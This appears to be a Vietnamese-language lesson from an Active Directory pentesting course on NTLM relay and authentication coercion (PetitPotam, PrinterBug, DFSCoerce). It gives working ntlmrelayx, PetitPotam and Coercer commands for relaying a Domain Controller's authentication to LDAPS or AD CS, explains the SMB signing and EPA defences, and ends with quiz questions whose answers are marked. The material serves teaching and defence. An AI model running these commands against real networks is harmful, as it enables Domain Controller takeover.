# 4. NTLM relay & coerce

<div class="muc-tieu">

**Sau bài này bạn sẽ:** hiểu NTLM relay (chuyển tiếp xác thực) và coercion (ép xác thực) — hai kỹ thuật nền tảng dưới ESC8 và nhiều tấn công AD khác — cùng vì sao SMB signing/EPA chặn được chúng.

</div>

## Hiểu: NTLM relay là gì

NTLM là giao thức xác thực kiểu thách-đáp (challenge-response). Khi máy A xác thực tới dịch vụ B, chúng trao đổi một chuỗi thách-đáp chứng minh A biết mật khẩu — *mà không gửi mật khẩu đi*.

Điểm yếu: nếu kẻ tấn công đứng *giữa*, nhận xác thực của A rồi **chuyển tiếp nguyên vẹn** sang một dịch vụ C khác, thì C tưởng kẻ tấn công *là* A. Kẻ tấn công không cần biết mật khẩu — chỉ cần làm "người chuyển thư".

```
   A (nạn nhân)                kẻ tấn công                C (dịch vụ đích)
   xác thực ──────────────▶   nhận & chuyển tiếp ──────▶  "chào A, mời vào"
                              (không biết mật khẩu A)
```

Công cụ chủ lực: **`ntlmrelayx.py`** (impacket). Đích relay phổ biến:

| Relay tới | Làm được gì |
| --- | --- |
| **LDAP/LDAPS (DC)** | Cấu hình RBCD hoặc Shadow Credentials trên một máy → chiếm máy đó |
| **AD CS Web Enrollment** | Xin chứng chỉ với tư cách nạn nhân → [ESC8](/ad-nangcao/adcs-esc8) |
| **SMB (máy khác)** | Chạy lệnh nếu nạn nhân là admin trên máy đó |

Ví dụ relay tới LDAP để lạm dụng RBCD, hoặc tới ADCS:

```bash
# Relay tới LDAP của DC, tự cấu hình quyền delegation (RBCD)
ntlmrelayx.py -t ldaps://dc01.corp.local --delegate-access

# Relay tới Web Enrollment của CA để xin chứng chỉ (ESC8, cách impacket)
ntlmrelayx.py -t http://ca.corp.local/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
```

(Certipy v5 gói sẵn phần ADCS relay trong `certipy relay` — xem [ESC8](/ad-nangcao/adcs-esc8). `ntlmrelayx` linh hoạt hơn cho các đích khác.)

## Hiểu: coercion — ép xác thực

Relay cần một nạn nhân *chịu* xác thực tới bạn. Bạn không phải ngồi chờ — có thể **ép** (coerce) máy tính tự kết nối tới bạn bằng cách lạm dụng các RPC "hợp lệ" của Windows. Nhiều giao thức Windows có hàm khiến máy chủ chủ động mở kết nối tới một đường dẫn bạn chỉ định:

| Kỹ thuật | Giao thức bị lạm dụng | Công cụ |
| --- | --- | --- |
| **PrinterBug** | MS-RPRN (Print Spooler) | SpoolSample, `printerbug.py` |
| **PetitPotam** | MS-EFSR (EFS RPC) | PetitPotam, `dementor.py` |
| **DFSCoerce** | MS-DFSNM | `dfscoerce.py` |
| Tổng hợp | nhiều cái một lúc | [Coercer](https://github.com/p0dalirius/Coercer) |

Mấu chốt nguy hiểm: nhắm vào **Domain Controller**, bạn ép được `DC01$` xác thực tới bạn — thường **không cần thông tin đăng nhập mạnh** (PetitPotam có biến thể chạy không cần credential). Đó là lý do coerce + relay là chuỗi cực mạnh.

```bash
# PetitPotam: ép <target> xác thực tới <listener> (máy bạn/relay)
python3 PetitPotam.py <listener_ip> <target_ip>

# Coercer: thử hàng loạt phương pháp coerce
coercer coerce -u user -p pass -d corp.local -l <listener_ip> -t <target_ip>
```

> PetitPotam lạm dụng hàm `EfsRpcOpenFileRaw` (và các hàm EFSR khác) qua named pipe LSARPC/EFSRPC. README của nó ghi rõ bản vá của Microsoft (CVE-2021-36942) là *vá chưa trọn*, và tắt dịch vụ EFS *không* chặn được hoàn toàn.

## Ráp lại: chuỗi coerce → relay điển hình

```
1. ntlmrelayx/certipy relay   — dựng relay tới đích (LDAP hoặc ADCS), lắng nghe
2. PetitPotam/Coercer         — ép DC xác thực tới relay
3. relay chuyển tiếp xác thực DC$ tới đích
4. kết quả: chứng chỉ của DC$ (ESC8), hoặc RBCD trên DC → chiếm DC
```

Đây đúng là cơ chế của [ESC8](/ad-nangcao/adcs-esc8), và cũng là cách phổ biến nhất để đi từ "một chỗ đứng trong mạng" tới "chiếm Domain Controller".

## Hiểu: vì sao signing & EPA chặn được

Relay hoạt động vì dịch vụ đích *không kiểm tra* rằng phiên xác thực thực sự đến từ máy gốc. Hai cơ chế đóng lỗ hổng này:

- **SMB signing (bắt buộc):** mỗi gói SMB được ký bằng khóa phiên. Kẻ relay không có khóa đó nên không ký được gói chuyển tiếp → relay tới SMB thất bại. *DC nên bắt buộc SMB signing.*
- **EPA (Extended Protection for Authentication)** trên HTTP/LDAPS: gắn xác thực vào kênh TLS cụ thể, nên xác thực bị relay sang kênh khác không hợp lệ → chặn relay tới Web Enrollment và LDAPS.
- **LDAP signing + channel binding:** tương tự cho LDAP.

## Chứng minh (Windows thật)

Trên GOAD hoặc máy HTB phù hợp: dựng `ntlmrelayx -t ldaps://dc --delegate-access`, coerce một máy bằng PetitPotam, quan sát RBCD được cấu hình tự động.

**Câu hỏi vì sao:** Vì sao bật SMB signing bắt buộc trên một máy lại ngăn được relay NTLM *tới* máy đó, dù không hề vá "lỗ hổng" nào?

::: details Đáp án
Relay không khai thác lỗ hổng phần mềm — nó lạm dụng việc dịch vụ không xác minh nguồn gốc phiên. SMB signing yêu cầu mỗi gói được ký bằng khóa phiên dẫn xuất từ quá trình xác thực. Kẻ relay chỉ chuyển tiếp các thông điệp xác thực, *không* nắm được khóa phiên, nên không ký được các gói sau đó → phiên relay bị từ chối. Signing gắn chặt phiên với bên thực sự biết mật khẩu, phá vỡ vai trò "người chuyển thư" của kẻ tấn công.
:::

## Tự kiểm tra

<div class="mcq">
<p class="mcq-q">1. Vì sao kẻ relay NTLM không cần biết mật khẩu/hash nạn nhân?</p>
<ul class="mcq-opts">
<li data-correct="true">Vì nó chỉ "chuyển thư" — nhận thách-đáp NTLM và chuyển nguyên vẹn sang dịch vụ đích</li>
<li>Vì nó crack hash tức thì</li>
<li>Vì nó dùng Kerberos</li>
<li>Vì NTLM không có mật khẩu</li>
</ul>
<div class="mcq-exp">

Dịch vụ đích xác thực nạn nhân; kẻ tấn công chỉ trung chuyển. Vì thế signing/EPA (ràng phiên với bên biết bí mật) mới chặn được.

</div>
</div>

<div class="mcq">
<p class="mcq-q">2. Vì sao coercion thường nhắm vào tài khoản máy của DC?</p>
<ul class="mcq-opts">
<li>Vì tài khoản máy không có mật khẩu</li>
<li data-correct="true">Vì ép được DC xác thực tới bạn (thường không cần credential mạnh), và danh tính DC$ có quyền replication</li>
<li>Vì DC dễ sập</li>
<li>Vì DC không có EDR</li>
</ul>
<div class="mcq-exp">

Coerce + relay DC$ → chứng chỉ/RBCD của DC → DCSync → chiếm domain.

</div>
</div>

<div class="mcq">
<p class="mcq-q">3. Vì sao bật SMB signing bắt buộc chặn được relay mà không vá "lỗ hổng" nào?</p>
<ul class="mcq-opts">
<li>Vì nó mã hóa toàn bộ lưu lượng</li>
<li>Vì nó tắt NTLM</li>
<li data-correct="true">Vì mỗi gói được ký bằng khóa phiên mà kẻ relay không có → không ký được gói chuyển tiếp</li>
<li>Vì nó đổi cổng SMB</li>
</ul>
<div class="mcq-exp">

Relay là thiếu xác minh nguồn gốc phiên; signing gắn phiên với bên thực sự biết bí mật.

</div>
</div>

→ Tiếp theo: [5. Kerberos delegation](/ad-nangcao/delegation)
